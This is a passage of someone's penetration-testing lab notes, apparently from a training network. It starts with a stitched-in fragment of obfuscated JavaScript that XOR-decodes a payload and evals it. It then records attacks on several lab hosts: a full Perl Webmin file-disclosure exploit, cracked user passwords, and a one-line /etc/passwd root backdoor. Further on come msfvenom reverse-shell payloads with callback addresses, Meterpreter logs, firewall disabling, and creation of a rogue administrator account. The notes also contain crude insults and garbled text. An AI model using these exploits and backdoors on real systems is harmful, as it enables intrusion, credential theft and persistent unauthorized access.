c16300c260f2525262527280a2d200c2d312c67476b595f483c23253a203a1218380a1b201c0f3b173c
2e313b252d32232a1d1f1011010304293a28260e06260c1509191e103c260e0f1404213c1e0d1c1206
211b360b2222170527053f3e3331302120372b636b597850786d6708390f09313d26133934280e3d3
d14232604022a22193922142e3131232e371e030939213a0d27322627382c3f083c243c050315371f3
32f3c271334021108110602130e3e00001f11130f0331424f416e120c0d2d3f08011d043011330f0e1e
17131e323326021421101e0c323a3a242d062c0c0b213e052a0d263e291d083634142037123f1d151
b392b310a031a320a2c3207322d0a240631233c3b17010328361324351c2630171f1e3f0e36123c0e1
b0f2a172d2b082034242e302d3010211b121026380b03002108383b391f302430371304292c3a1909
312026203b2e1d1b3e07282a03383a1e031020002f3d276b54442336232e382e2e2c2a27022e11131

## Page 368

61d021e360d3a25153a182b022504093d2c2006383d071521113d113c0208040428242d2c0f28070c
3f023c38142f3910021b0c311f0215111b6b42442f2036240d3a2b160b002d1d06213e2f1e342a25371
9103c210911073834102237340d1338232417001f2f1a262239001a3d2d281f3c2e2b2a23030c07391
5101031210904202628132b1053333736391a3d0c27386723130e140c163c0e3d1b202f2d0c0a3d28
070f0c2605041f13182a04053709053b2e252226351a2a3c0e3b3f0b151d1915180d05093128030226
14230b09381e121a04242f1e10032f190f0b3a2421101f1f0a7f2f19302613240e3c283d0a251c023a10
3e1d1b0602330e1b2d1d1830141e3f0b30612d1e371d3f0b201c3010263c30341b042c032331013b2
a0b2f3d38280301100c1c38332a3e28050b3d1808282b250500310e16180d20012e310010222e3d2d
3c414d5308013b270b18280e15081406393111083d3a102d0a291d2c313f09110f20221f636a592d0a
2b232a1f251d4a0b3c3422231c0c132d3833352903010b3a7915072c27202b22303b120b0f250f3c2a
20011a350d1f0208021c3209191805152c605e2c39240f260c0a1c603626233c25002533290e09102d
0c6673252e12050c293d170d200e09050f3d1b3e1502030d022a3b1c0c3001253e101a0c3e373d0415
0b2d1c0c223b1e312d0904142c110808232d280f070006353f10080e3e0d16002a263f1e08171a0839
0f21023e5862470d062034311f2d0429686b67586952130120352c20573a003c1f290e2e1b12092279
321a033c2b011a2c37202605000020241811392809140e1e11192326012416000103313e0f2111330
a2a392f3e34203f113618170e291e1a48487b616a6c042f102635331324074419032b361930050e053
d081b2327150f0139331a380b2c2c0c373d0526113d192909030f1003232e24341a080b1f39171b042
9082c1b033452621214487371610b0c790678301b0f7b0a540c12247334492d393d66244a2f3511582
d61270b0c790678321b0f7b0a540c12247334492d393d66244a2f3511582d61270b0c790678321b0f7
b0a540c12247334492d393d66244a2f3511582d61270b0c790678321b0f7b0a540c12247334492d393
d66244a2f3511582d61270b0c790678321b0f7b0a540c12247334492d393d66244a2f3511582d61270
b0c790678321b0f7b0a540c12247334492d393d66244a2f3511582d61270b0c790678321b0f7b0a540
c12247334492d393d66244a2f3511582d61270b0c790678321b0f7b0a540c12247334492d393d66244
a2f3511582d61270b0c790678321b0f7b0a540c6c6a25380b694d21767a5a7b5244016e6d631e3b0c3
c1c3e2d321f0c03243d280b36293a4b2433291d3f015f48277a687e0200270d0f13122121300d291d3
02e3128353b0d2e27650d051c2f717e770972183e37355a3f49594808013b270b18280e1508140639
3111083d3a102d0a291d2c313f09110f20221f6d240b2a2024332a1f251d5f15';
var caWBFtbUghtdKEb = '';
for (i = 0;i<AdgSRaFrrJNIEPZLzogjdIGN.length;i+=2) {
caWBFtbUghtdKEb += String.fromCharCode(parseInt(AdgSRaFrrJNIEPZLzogjdIGN.substring(i, i+2),
16));
}
var DmdYSRmCZeCGNhPbDhKFo = location.search.substring(1);
var PNbemvtKTuaoIuC = '';
for (i=0;i<caWBFtbUghtdKEb.length;i++) {
PNbemvtKTuaoIuC += String.fromCharCode(caWBFtbUghtdKEb.charCodeAt(i) ^
DmdYSRmCZeCGNhPbDhKFo.charCodeAt(i%DmdYSRmCZeCGNhPbDhKFo.length));
}
window["eval".replace(/[A-Z]/g,"")](PNbemvtKTuaoIuC);



</script>
</head>
<body>
<span
id="fykLiakPwkgmmAlXilKfETmAWeTikoSMuwRuRRqfuhJuOrzpMqdGOrhDLgIQEbFYmFhJlKCBWPYT

## Page 369

MqpjiTy"><iframe
src="/yCerUxICxlnFAJFdXfnYodhaPomYdMSgUFeZEwkGDkvdotUfKigeSXRqSraulMkrQRwswOuGGiV
WPSQPeKxgs.gif"
onload="YXgpdXmMjbiJeZMGcnkdhTGHjQOLSpsNRJMlwvMSuksiLoVpqpCTJfQJgnBdqBQzzTUgxgYfg
OHqqMExQNI(event)" /></span></body></html>
</body>
</html>




10.11.1.141
Sunday, April 29, 2018
11:05 PM


completed NSE at 18:03, 0.22s elapsed
Nmap scan report for 10.11.1.141
Host is up, received arp-response (0.11s latency).
Not shown: 997 closed po rts
Reason: 997 resets
PORT STATE SERVICE REASON             VERSION
22/tcp open ssh syn-ack ttl 64 OpenSSH 4.0 (protocol 2.0)
| ssh-hostkey:
| 1024 fe:cd:bb:f6:36:d4:59:62:92:b4:10:e4:75:04:43:54 (DSA)
|_ 1024 9a:99:25:75:ac:04:e5:f9:f7:21:c6:f5:88:4f:12:6a (RSA)
111/tcp open rpcbind syn-ack ttl 64 2 (RPC #100000)
| rpcinfo:
| program version port/proto service
| 100000 2          111/tcp rpcbind
|_ 100000 2          111/udp rpcbind
10000/tcp open http syn-ack ttl 64 MiniServ 0.01 (Webmin
httpd)
|_http-favicon: Unknown favicon MD5:
1F4BAEFFD3C738F5BEDC24B7B6B43285
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html; Charset=iso-8859-1).
MAC Address: 00:50:56:B8:4B:46 (VMware)

## Page 370

Device type: firewall|general purpose|WAP|proxy server|PBX|media
device|broadband router


Running (JUST GUESSING): Linux 2.6.X (93%), Cisco embedded (93%), Ruckus
embedded (92%), Riverbed embedded (91%), FreeBSD 6.X (89%), Sony
embedded (88%), Zhone embedded (88%)
OS CPE: cpe:/o:linux:linux_kernel:2.6 cpe:/h:cisco:sa520
cpe:/o:linux:linux_kernel:2.6.28 cpe:/h:ruckus:7363
cpe:/h:riverbed:steelhead_200 cpe:/h:cisco:uc320w
cpe:/o:freebsd:freebsd:6.2
Aggressive OS guesses: Cisco SA520 firewall (Linux 2.6) (93%), Linux 2.6.28
(93%), Linux 2.6.9 - 2.6.27 (93%), Ruckus 7363 WAP (92%), Linux 2.6.9 (92%),
Linux 2.6.30 (91%), Linux 2.6.9 (CentOS 4.4) (91%), Riverbed Steelhead 200
proxy server (91%), Linux 2.6.18 (91%), Linux 2.6.11 (90%)
No exact OS matches for host (test conditions non-ideal).
Uptime guess: 49.709 days (since Sun Mar 11 00:02:03 2018)
Network Distance: 1 hop
TCP Sequence Prediction: Difficulty=200 (Good luck!)
IP ID Sequence Generation: All zeros

TRACEROUTE
HOP RTT   ADDRESS
1 106.78 ms 10.11.1.141

NSE: Script Post-scanning.c


So we can use the module admin/webmin/file_disclousre to get a file from the
server

Now try to crack the ssh keys

http://digitaloffense.net/tools/debian-
openssl/debian_ssh_rsa_2048_x86.tar.bz2

http://scx020c07c.blogspot.co.uk/2012/09/privilege-escalation-pwnos.html

## Page 371

http://10.11.1.141:10000/session_login.cgi

the service runnning that need to be checked :

64 MiniServ 0.01 (Webmin httpd)

OpenSSH 4.0 (protocol 2.0)



PORT STATE SERVICE REASON                 VERSION
22/tcp open ssh syn-ack ttl 64 OpenSSH 4.0 (protocol 2.0)
| ssh-hostkey:
| 1024 fe:cd:bb:f6:36:d4:59:62:92:b4:10:e4:75:04:43:54 (DSA)
|_ 1024 9a:99:25:75:ac:04:e5:f9:f7:21:c6:f5:88:4f:12:6a (RSA)
111/tcp open rpcbind syn-ack ttl 64 2 (RPC #100000)
| rpcinfo:
| program version port/proto service
| 100000 2           111/tcp rpcbind
|_ 100000 2           111/udp rpcbind
10000/tcp open http syn-ack ttl 64 MiniServ 0.01 (Webmin httpd)
|_http-favicon: Unknown favicon MD5:
1F4BAEFFD3C738F5BEDC24B7B6B43285
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html; Charset=iso-8859-1).
MAC Address: 00:50:56:B8:4B:46 (VMware)
Device type: firewall|general purpose|WAP|proxy server|PBX|media
device|broadband router
Running (JUST GUESSING): Linux 2.6.X (93%), Cisco embedded (93%), Ruckus
embedded (92%), Riverbed embedded (91%), FreeBSD 6.X (89%), Sony
embedded (88%), Zhone embedded (88%)
OS CPE: cpe:/o:linux:linux_kernel:2.6 cpe:/h:cisc

## Page 372

ruby /pentest/exploits/exploitdb/platforms/multiple/remote/5632.rb
192.168.56.101 bob /root/Downloads/rsa/2048



Use the script your self and get a fucking CMD log posing pussy



#!/usr/bin/perl
#          Exploit for WEBMIN and USERMIN less than 1.29x         ARBITARY
REMOTE FILE DISCLOSURE
#          Thrusday 13th July 2006
#          Vulnerability Disclosure at securitydot.net
#          Coded by UmZ! umz32.dll@gmail.com
#
#
#
#          Make sure you have LWP before using this exploit.
#          USE IT AT YOUR OWN RISK
#
#          GREETS to wiseguy, Anonymous Individual, Uquali......Jhant...
Fakhru... etc........................
#          for other.. like AHMED n FAIZ ... (GET A LIFE MAN).


use LWP::Simple;

if (@ARGV < 3) {
          print("Usage: $0 <url> <port> <filename>\n");
          print("Define full path with file name \n");
           print("Example: ./webmin.pl blah.com 10000 /etc/passwd\n");
           exit(1);
          }

           ($target, $port,$filename) = @ARGV;

         print("WEBMIN EXPLOIT !!!!! coded by UmZ!\n");
         print("Comments and Suggestions are welcome at umz32.dll [at]
         gmail.com\n");

## Page 373

print("Vulnerability disclose at securitydot.net\nI am just coding it in
           perl 'cuz I hate PHP!\n");
           print("Attacking $target on port $port!\n");
           print("FILENAME: $filename\n");


           $temp="/..%01" x 40;

my $url= "http://". $target. ":" . $port ."/unauthenticated/".$temp . $filename;

$content=get $url;
print("\n FILE CONTENT STARTED");
print("\n -----------------------------------\n");

print("$content");
print("\n -------------------------------------\n");



So we can see the passwd and shadow file, which is perfect! We used John to
crack it.

We first got both of the files, into a text file then run :

unshadow /root/Desktop/passwd.txt /root/Desktop/shadow.txt >
/root/Desktop/realass.txt

Then ran john against the realass.txt

john /root/Desktop/realass.txt --format=aix-smd5 --
wordlist=/usr/share/wordlists/rockyou.txt

//commands used to crack the shadow/passwd
It will start to crack them



root@kali:~/Downloads/lab-connection(1)# john /root/Desktop/realass.txt --
format=aix-smd5 --wordlist=/usr/share/wordlists/rockyou.txt --show

## Page 374

Invalid options combination or duplicate option: "--show"


root@kali:~/Downloads/lab-connection(1)# john /root/Desktop/realass.txt --
show



//result
bob:BUGZBUNNY:500:500::/home/bob:/bin/bash
alice:loading1:501:501::/home/alice:/bin/bash



So I managed to get the shows and pass then crack it got a ssh

Then we managed to do a lFI and call a CGI-bin file I created . THINK HOW THE
LFI WORKs! WHAT LANG IT USES SO IT DIDN’T DO PHP or sh but it execu e cgi-
bin, maybe it would be perl.

Advice next time ! Enumerate more and more and more! about the application
you are attacking what it runs and how it runs! Maybe look at the config files
within the user/share/<application name>


The CGI file created. It was a basic echo file that added user attacker to the
/etc/passwd . But look at the lang the application that you have LFI on uses!
Also if the LFI we have has high permissions then... all we need is a malicious
file to be called via that LFI... then it is like root has execute it !!! So what
malicious file we wants ?
On linux = add user to /etc/passwd or add a user but the file that contains
that must be in the language the application that is the caller speaks!

But the file was created as ".cgi" that is why it worked!!

Next time create multiple extension files and have something simple if you
have LFI or some sort of command exec and it has ROOT privileged .


[bob@fc4 tmp]$ cat test.cgi

## Page 375

echo "attacker::0:0:attacker:/root:/bin/bash" >> /etc/passwd

[bob@fc4 tmp]$ cat vuln.cgi

echo "attacker::0:0:attacker:/root:/bin/bash" >> /etc/passwd


Ssh keys :

[root@fc4 .ssh]# cat authorized_keys
ssh-rsa
AAAAB3NzaC1yc2EAAAABIwAAAQEAzx6C2kxbb2qPx9eRyW072CYpMhpa2zAlz
gdBcElRS49cvTJlDcjqvC8DlpZL9FplzcfpCmD2xisb0VdHUtG2iteYQG5WaxUEeHd
4t9XRqA9zCU3QjKq4jIDoT1A54HYLoEBk/jTxjUbaczfoFSgcZEOivBIZEM6usJW4g
Dgbpok1UoxHfmn7rRs43rgBKxKMpFZyp0+MsDlvKMZUie6F0mY60E2YSlwoyLAJ
Ki0q1/oWB5Kmd3YtP20LIsVqvmbX7zcMXwXgztff0Wxj1dps0x6i1StYx1l14sU84c
omlceyZjzeYpqMoL+4OtWt4goqTqpiQasnXfv2vhNvCQXQaQ== root@explorer

## Page 376

So the attack was



10.11.1.226
04 May 2018
15:07




The nmap enumeration scan showed the machine only works on two ports,
RDP and FTP :



Initiating NSE at 10:18
Completed NSE at 10:18, 0.00s elapsed

## Page 377

Nmap scan report for 10.11.1.226
Host is up, received arp-response (0.33s latency).
Not shown: 998 filtered ports
Reason: 998 no-responses
PORT     STATE SERVICE         REASON         VERSION
21/tcp open ftp            syn-ack ttl 128 GuildFTPd
3389/tcp closed ms-wbt-server reset ttl 128
MAC Address: 00:50:56:89:55:6F (VMware)
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows



 So the service GuildFTPd accepts anonymous user login, so we can login and
check the files.

The C drive was shared on the FTP managed to check the FTP and the
install.log and also the servers py which showed it installed

C:\Program Files\Allied Telesyn\AT-TFTP Server 1.9\bwcc32.dll

So I looked for exploits on both of them, it turned that exploits for AT-TFTP was
there.

So after looking around I managed to find a metasploit module which failed to
work but then a python script that contains the exploit from metasploit which I
had to modify:

The link :
https://github.com/Re4son/AT-
TFTP_Long_Filename/blob/master/attftp_long_filename.py
Reference https://xz.aliyun.com/t/7
https://netsec.ws/?p=262

I had to modify parts of the scripts I will save the script to the gdrive
 change the shellcode add the payload into it.

//the machine is a server 2003 sp1 but for somerason the xp sp3 works ..
msfvenom -p windows/meterpreter/reverse_nonx_tcp LHOST=10.11.0.162 LPORT=4444 R > payload

## Page 378

perl -e 'print "\x81\xec\xac\x0d\x00\x00"' > stackadj

cat stackadj payload > shellcode

cat shellcode | msfvenom -e x86/shikata_ga_nai -b "\x00" -a x86 --platform win -f python




//how to execute the script

python atfp.py 10.11.1.226 69 10.11.0.72




//poc of the shell connecting back


payload => windows/meterpreter/reverse_nonx_tcp
msf exploit(multi/handler) > options


Module options (exploit/multi/handler):


  Name Current Setting Required Description
  ---- --------------- -------- -----------



Payload options (windows/meterpreter/reverse_nonx_tcp):


  Name        Current Setting Required Description
  ----    --------------- -------- -----------
 EXITFUNC process                  yes    Exit technique (Accepted: '', seh, thread,
process, none)
  LHOST                   yes       The listen address

## Page 379

LPORT     443 yes      The listen port



Exploit target:


//this will make sure you have been migrated to a more stable process :)


Can also be done manual " migrate <current pid> -P <newpid> "
Make sure you set the : set AutoRunScript post/windows/manage/migrate
^Cmsf exploit(multi/handler) > run


[*] Started reverse TCP handler on 10.11.0.72:443
[*] Transmitting intermediate stager for over-sized stage...(216 bytes)
[*] Sending stage (179779 bytes) to 10.11.1.226


[*] Meterpreter session 21 opened (10.11.0.72:443 -> 10.11.1.226:1036) at
2018-05-04 15:42:12 +0100
[*] Session ID 21 (10.11.0.72:443 -> 10.11.1.226:1036) processing
AutoRunScript 'post/windows/manage/migrate'
[*] Running module against JOE
[*] Current server process: tftpd.exe (3244)
[*] Spawning notepad.exe process to migrate to
[+] Migrating to 2192




//commands ran



msfvenom -p - -b \x00 -a x86 --platform Windows -e x86/shikata_ga_nai -f
python
 134 cat payload

## Page 380

135 hexdump -C payload
 136 ruby /usr/share/metasploit-framework/tools/nasm_shell.rb
 137 locate nasm_shell
 138 ruby /usr/share/metasploit-framework/tools/exploit/nasm_shell.rb
 139 perl -e 'print "\x81\xec\xac\x0d\x00\x00"' > stackadj
 140 cat stackadj payload > shellcode
 141 hexdump -C shellcode
 142 cat shellcode | msfencode -b '\x00' -e x86/shikata_ga_nai -t python
 143 cat shellcode




[*] Started reverse TCP handler on 10.11.0.72:443
[*] Transmitting intermediate stager for over-sized stage...(216 bytes)
[*] Sending stage (179779 bytes) to 10.11.1.226
[*] Meterpreter session 4 opened (10.11.0.72:443 -> 10.11.1.226:1044) at
2018-05-04 16:59:56 +0100
[*] Session ID 4 (10.11.0.72:443 -> 10.11.1.226:1044) processing AutoRunScript
'post/windows/manage/migrate'
[*] Running module against JOE
[*] Current server process: tftpd.exe (3316)
[*] Spawning notepad.exe process to migrate to
[+] Migrating to 2180




[*] Started reverse TCP handler on 10.11.0.72:443
[*] Transmitting intermediate stager for over-sized stage...(216 bytes)
[*] Sending stage (179779 bytes) to 10.11.1.226
[*] Meterpreter session 22 opened (10.11.0.72:443 -> 10.11.1.226:1131) at
2018-05-04 17:18:31 +0100

## Page 381

meterpreter > shell


[*] Session ID 22 (10.11.0.72:443 -> 10.11.1.226:1131) processing
AutoRunScript 'post/windows/manage/migrate'
[*] Running module against JOE
Microsoft Windows [Version 5.2.3790]
(C) Copyright 1985-2003 Microsoft Corp.


C:\WINDOWS\system32>[*] Current server process: tftpd.exe (3660)
[*] Spawning notepad.exe process to migrate to
[+] Migrating to 1912



//exploiting MS11-080 AFD.sys

https://github.com/AusJock/Privilege-Escalation/blob/master/Windows/MS11-080%20-
%20AFD.sys/MS11-080.exe




Dir /a is needed coz the administrator account is hidden



C:\Documents and Settings\Administrator\Desktop>dir /a
dir /a
Volume in drive C has no label.
Volume Serial Number is 801B-EF81

Directory of C:\Documents and Settings\Administrator\Desktop

08/18/2015 02:14 AM <DIR>        .
08/18/2015 02:14 AM <DIR>        ..
05/20/2016 10:30 PM         32 network-secret.txt
02/26/2015 07:23 PM         35 proof.txt
       2 File(s)    67 bytes

## Page 382

2 Dir(s) 5,655,322,624 bytes free

C:\Documents and Settings\Administrator\Desktop>type proof.txt
type proof.txt
638cbe42cd7024845755ab4d8ce40c0d

C:\Documents and Settings\Administrator\Desktop>type network-secret.txt
type network-secret.txt
7eab8563146f16140c769072580cbcb3
C:\Documents and Settings\Administrator\Desktop>whoami
whoami
nt authority\system

C:\Documents and Settings\Administrator\Desktop>

## Page 383

once you disable the firewall you can use

ms08-067 to exploit from metaploit

//how to disbale fw

netsh firewall set service remotedesktop enable

## Page 384

reg add
"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server"
/v fDenyTSConnections /t REG_DWORD /d 0 /f

netsh firewall set service remotedesktop enable



route add 10.1.1.0 255.255.255.0 4
then start socks4 proxy server....
u can then use proxychains to "socksify" anythin


//Network Pivioting
so to piviot to another network

- you need to first add the route to your session so :

route add 10.1.1.0 255.255.255.0 <session numbner >

Then check the route by doing "route get <subnet network/ 10.1.1.1"

if it is not what you want then delete it all "route flash "

so after checking the route is added correctly

we can use the below aux scanner to scan for the subnet
aux/scanner/portscan/tcp



psexec \\joe reg add "hklm\system\currentcontrolset\control\terminal server"
/f /v fDenyTSConnections /t REG_DWORD /d 0




//how to disable fw

netsh firewall set service remotedesktop enable

## Page 385

//adding behnam and also enabling RDP


C:\WINDOWS>cd system32
cd system32

C:\WINDOWS\system32>hostname
hostname
joe



C:\WINDOWS\system32>
psexec \\joe reg add "hklm\system\currentcontrolset\control\terminal server"
/f /v fDenyTSConnections /t REG_DWORD /d 0

C:\WINDOWS\system32>psexec \\joe reg add
"hklm\system\currentcontrolset\control\terminal server" /f /v
fDenyTSConnections /t REG_DWORD /d 0
'psexec' is not recognized as an internal or external command,
operable program or batch file.


//rdp enable

C:\WINDOWS\system32>reg add
"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server"
/v fDenyTSConnections /t REG_DWORD /d 0 /f
reg add
"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server"
/v fDenyTSConnections /t REG_DWORD /d 0 /f
The operation completed successfully.

//add behnam

C:\WINDOWS\system32>net user behnam behnam /add

## Page 386

net user behnam behnam /add
The command completed successfully.


C:\WINDOWS\system32>whoami
whoami
joe\joe


//add behnam to administrators


C:\WINDOWS\system32>net localgroup administrators behnam /add
net localgroup administrators behnam /add
The command completed successfully.
Write the notes foir

netsh firewall set opmode disable

From <https://ccm.net/faq/994-enabling-disabling-the-firewall-using-command-line>




Tools to play with
06 May 2018
02:52


The use of powersploit

https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc

The use of minizik on kali

S

Sqlserver stuff withj 227
BOF and also tunneling play with them .


https://www.google.com/search?client=ubuntu&channel=fs&q=nishang&ie=utf-8&oe=utf-8

## Page 387

Good tools

https://github.com/Muhammd/Awesome-Pentest
https://github.com/Muhammd/Awesome-Hacking#awesome-honeypots



227
Sunday, May 6, 2018
4:41 PM


The use of VNC bypass authencation I was managed to get access to the box
which it had the password and username on it

proof.txt

257ea6949c88af6e0b160805b34fdab5


https://www.exploit-db.com/exploits/36932/
python '/root/Downloads/36932.py'

Enumeration shows multiple ways to get in , try the use of sqlmap or some tool
similar to it

It is also vulnerable to (MS08-067) using nmap


FTP u can upload so can smb using nullsessions.


The details of the commands used are below :

KEY COMMANDS :


//enumeration for smb

//checking the shares as normal

## Page 388

oot@kali:~# smbclient -L //10.11.1.227
WARNING: The "syslog" option is deprecated
Enter WORKGROUP\root's password:

    Sharename      Type Comment
    --------- ---- -------
    IPC$       IPC    Remote IPC
    share       Disk
    ADMIN$        Disk Remote Admin
    C$        Disk Default share

    Server           Comment
    ---------      -------

    Workgroup       Master
    --------- -------



//try to connect

so i am just logged into the SMB now :

smbclient //10.11.1.227/IPC$ -N
smbclient //10.11.1.227/share -N -->




Nmap scan report for 10.11.1.227
Host is up (0.12s latency).
Not shown: 987 closed ports
PORT STATE SERVICE VERSION
21/tcp open ftp         Microsoft ftpd 5.0
25/tcp open smtp         Microsoft ESMTP 5.0.2195.5329
80/tcp open http         Microsoft IIS httpd 5.0
135/tcp open msrpc          Microsoft Windows RPC
139/tcp open netbios-ssn Microsoft Windows netbios-ssn
443/tcp open https?

## Page 389

445/tcp open microsoft-ds Microsoft Windows 2000 microsoft-ds
1025/tcp open msrpc      Microsoft Windows RPC
1026/tcp open msrpc      Microsoft Windows RPC
1028/tcp open msrpc      Microsoft Windows RPC
3372/tcp open msdtc      Microsoft Distributed Transaction Coordinator
5800/tcp open vnc-http RealVNC 4.0 (resolution: 400x250; VNC TCP port:
5900) --> vuln
5900/tcp open vnc      VNC (protocol 3.8)
1025/tcp open NFS-or-IIS
1026/tcp open LSA-or-nterm
1028/tcp open unknown


MAC Address: 00:50:56:B8:CB:DB (VMware)
Service Info: Host: jd.acme.local; OSs: Windows, Windows 2000; CPE:
cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_2000

Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at
https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 65.23 seconds
      Raw packets sent: 1117 (49.132KB) | Rcvd: 1077 (43.120KB)
root@kali:~#


enum4linux run that it will give you everything you need to know if it has Null
session or not !

using the tool gave the list of uers on the machine : rpcclient -U "" 10.11.1.227

rpcclient $> enumdomusers
user:[admin] rid:[0x3ef]
user:[Administrator] rid:[0x1f4]
user:[backup] rid:[0x3ee]
user:[david] rid:[0x3f1]
user:[gary] rid:[0x3f5]
user:[Guest] rid:[0x1f5]
user:[homer] rid:[0x3f9]
user:[IUSR_SRV2] rid:[0x3fc]
user:[IWAM_SRV2] rid:[0x3fb]

## Page 390

user:[john] rid:[0x3f2]
user:[lee] rid:[0x3f7]
user:[lisa] rid:[0x3f3]
user:[mark] rid:[0x3f4]
user:[ned] rid:[0x3f8]
user:[nick] rid:[0x3f6]
user:[simon] rid:[0x3f0]
user:[sqlusr] rid:[0x3ed]
user:[todd] rid:[0x3fa]
user:[TsInternetUser] rid:[0x3e8]
rpcclient $>



//SMB 445

smb-os-discovery:
| OS: Windows 2000 (Windows 2000 LAN Manager)
| OS CPE: cpe:/o:microsoft:windows_2000::-
| Computer name: jd
| NetBIOS computer name: JD\x00
| Workgroup: WORKGROUP\x00
|_ System time: 2018-05-06T13:53:40+02:00
| smb-security-mode:
| account_used: guest
| authentication_level: user
| challenge_response: supported
|_ message_signing: disabled (dangerous, but default)
|_smbv2-enabled: Server doesn't support SMBv2 protocol



Service Info: Host: jd.acme.local; OSs: Windows, Windows 2000; CPE:
cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_2000

Host script results:
|_clock-skew: mean: -2m14s, deviation: 0s, median: -2m14s
| ms-sql-info:
| Windows server name: JD
| 10.11.1.227\MSSQLSERVER:

## Page 391

| Instance name: MSSQLSERVER
| Version:
|    name: Microsoft SQL Server 2000 RTM
|    number: 8.00.194.00
|    Product: Microsoft SQL Server 2000
|    Service pack level: RTM
|    Post-SP patches applied: false
| TCP port: 27900
| Named pipe: \\10.11.1.227\pipe\sql\query
|_ Clustered: false
| nbstat: NetBIOS name: JD, NetBIOS user: <unknown>, NetBIOS MAC:
00:50:56:b8:cb:db (VMware)
| Names:
| JD<00>           Flags: <unique><active>
| JD<20>           Flags: <unique><active>
| WORKGROUP<00>            Flags: <group><active>
| INet~Services<1c> Flags: <group><active>
| WORKGROUP<1e>            Flags: <group><active>
| JD<03>           Flags: <unique><active>
|_ IS~JD\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00<00> Flags:
<unique><active>




|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
25/tcp open smtp         Microsoft ESMTP 5.0.2195.5329
| smtp-commands: jd.acme.local Hello [10.11.0.162], AUTH GSSAPI NTLM
LOGIN, AUTH=LOGIN, TURN, ATRN, SIZE 2097152, ETRN, PIPELINING, DSN,
ENHANCEDSTATUSCODES, 8bitmime, BINARYMIME, CHUNKING, VRFY, OK,
|_ This server supports the following commands: HELO EHLO STARTTLS RCPT
DATA RSET MAIL QUIT HELP AUTH TURN ATRN ETRN BDAT VRFY
| smtp-ntlm-info:
| Target_Name: JD
| NetBIOS_Domain_Name: JD
| NetBIOS_Computer_Name: JD
| DNS_Domain_Name: jd.acme.local
| DNS_Computer_Name: jd.acme.local
|_ Product_Version: 5.0.2195

## Page 392

80/tcp open http       Microsoft IIS httpd 5.0




smb-vuln-ms06-025.nse
smb-vuln-ms07-029.nse
smb-vuln-ms08-067.nse
smb-vuln-ms10-054.nse
smb-vuln-ms10-061.nse
smb-vuln-ms17-010.nse


nmap --script smb-os-discovery.nse 10.11.1.227 -T 4
nmap --script smb-vuln-ms10-061.nse 10.11.1.227 -T 4
nmap --script smb-vuln-ms10-054.nse 10.11.1.227 -T 4
nmap --script smb-vuln-ms08-067.nse 10.11.1.227 -T 4 --->> vuln


Host script results:
| smb-vuln-ms08-067:
| VULNERABLE:
| Microsoft Windows system vulnerable to remote code execution (MS08-
067)
| State: VULNERABLE
| IDs: CVE:CVE-2008-4250
|      The Server service in Microsoft Windows 2000 SP4, XP SP2 and SP3,
Server 2003 SP1 and SP2,
|      Vista Gold and SP1, Server 2008, and 7 Pre-Beta allows remote
attackers to execute arbitrary
|      code via a crafted RPC request that triggers the overflow during path
canonicalization.
|
| Disclosure date: 2008-10-23
| References:
|    https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2008-4250
|_ https://technet.microsoft.com/en-us/library/security/ms08-067.aspx

Nmap done: 1 IP address (1 host up) scanned in 11.11 seconds

## Page 393

nmap --script smb-vuln-ms07-029.nse 10.11.1.227 -T 4

nmap --script smb-vuln-checker.nse 10.11.1.227 -T 4

//enumeration for smb

//checking the shares as normal

oot@kali:~# smbclient -L //10.11.1.227
WARNING: The "syslog" option is deprecated
Enter WORKGROUP\root's password:

    Sharename      Type Comment
    --------- ---- -------
    IPC$       IPC    Remote IPC
    share       Disk
    ADMIN$        Disk Remote Admin
    C$        Disk Default share

    Server         Comment
    ---------    -------

    Workgroup       Master
    --------- -------



//try to connect to the SMB

so i am just logged into the SMB now :

smbclient //10.11.1.227/IPC$ -N
smbclient //10.11.1.227/share -N -->

## Page 394

so we can put a "exe" in the share then call it ? cannot call via smb obv but its
there :)

we can use the stmp bufferover flow
we can try the VNC and FTP



msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.11.0.162
LPORT=444-f exe > shell.exe
+


proof.txt

257ea6949c88af6e0b160805b34fdab5


sf auxiliary(scanner/mssql/mssql_ping) > run

[*] 10.11.1.227:      - SQL Server information for 10.11.1.227:
[+] 10.11.1.227:      - ServerName = JD
[+] 10.11.1.227:      - InstanceName = MSSQLSERVER
[+] 10.11.1.227:      - IsClustered = No
[+] 10.11.1.227:      - Version       = 8.00.194
[+] 10.11.1.227:      - np          = \\JD\pipe\sql\query
[+] 10.11.1.227:      - tcp         = 27900
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed

## Page 395

229
Monday, May 7, 2018
12:48 AM


Check the smpt check the pop accounts for emails and impad
Do a full UDP and TCP scan always!!


t shown: 988 filtered ports
Reason: 988 no-responses
PORT STATE SERVICE           REASON        VERSION
21/tcp open tcpwrapped syn-ack ttl 128
23/tcp closed telnet      reset ttl 128
25/tcp open smtp          syn-ack ttl 128 hMailServer smtpd
80/tcp open http         syn-ack ttl 128 Microsoft IIS httpd 6.0
110/tcp open pop3          syn-ack ttl 128 hMailServer pop3d
135/tcp open msrpc          syn-ack ttl 128 Microsoft Windows RPC
139/tcp open netbios-ssn syn-ack ttl 128 Microsoft Windows netbios-ssn
143/tcp open imap          syn-ack ttl 128 hMailServer imapd
443/tcp closed https       reset ttl 128
1025/tcp open msrpc          syn-ack ttl 128 Microsoft Windows RPC
2869/tcp closed icslap      reset ttl 128
3389/tcp open ms-wbt-server syn-ack ttl 128 Microsoft Terminal Service
MAC Address: 00:50:56:B8:A3:C6 (VMware)
Service Info: Host: MAIL; OS: Windows; CPE: cpe:/o:microsoft:windows

Read data files from: /usr/bin/../share/nmap


hMailServer smtpd

